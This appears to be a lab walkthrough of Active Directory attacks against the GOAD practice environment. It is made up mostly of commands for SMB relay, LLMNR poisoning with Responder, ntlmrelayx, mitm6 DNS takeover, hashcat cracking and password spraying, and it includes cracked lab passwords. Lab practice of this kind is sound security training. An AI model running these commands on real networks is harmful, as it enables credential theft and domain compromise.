# Initial Attacks

## SMB Relay

```shell
nxc smb 10.1.0.0/24 --gen-relay-list relay_list.txt
```

Result:

```
10.1.0.23  
10.1.0.22
```

Start `responder`:

```shell
sudo ./Responder.py -I eth0 -v
```

SMB relay with `ntlmrelayx`:

```shell
impacket-ntlmrelayx -tf relay_list.txt -l dumps/loot -smb2support -socks --keep-relaying
```

![north-llmnr-poisoning-smb-relay](../../images/ad/goad/north-llmnr-poisoning-smb-relay.png)

## LLMNR Poisoning

Poison DNS and capture NTLMv2 hashes:

```
sudo ./Responder.py -I eth0 -v
```

![north-llmnr-poisoning](../../images/ad/goad/north-llmnr-poisoning.png)

Cracking the captured hashes:

```shell
hashcat -m 5600 hashes.txt /usr/share/wordlists/rockyou.txt
```

Recovered the `robb.stark` password:

```
sexywolfy
```

## DNS takeover via IPv6

```
sudo mitm6 -d north.sevenkingdoms.local -d sevenkingdoms.local -d essos.local
```


**Attacking winterfell**

Dump loot:

```shell
impacket-ntlmrelayx -6 -wh attackerwpad.north.sevenkingdoms.local -t ldap://10.1.0.11 -l dumps/loot
```

![north-mitm6-relay](../../images/ad/goad/north-mitm6-relay.png)

**Cannot create backdoor user due to constraint failing!**
## Plaintext Password

After enumerating users with `robb.stark`, a cleartext password for user `samwell.tarly` is found in the description property:

![north-users-enumetation](../../images/ad/goad/north-users-enumetation.png)

## Password Spraying
### WINTERFELL

Using this [script](https://github.com/ojack69/jacks-corner/blob/main/scripts/PowerShell/PasswordSprayer.ps1), perform password spraying using the username as password:

```powershell
.\PasswordSprayer.ps1 -UsernameAsPassword
```

![north-password-spraying](../../images/ad/goad/north-password-spraying.png)

### KINGSLANDING

Using this [script](https://github.com/ojack69/jacks-corner/blob/main/scripts/PowerShell/PasswordSprayer.ps1), perform password spraying using the secret decrypted in [Shares Enumeration](#shares-enumeration):

```powershell
.\PasswordSprayer.ps1 -Password powerkingftw135
```

![sevenkingdoms-password-spraying](../../images/ad/goad/sevenkingdoms-password-spraying.png)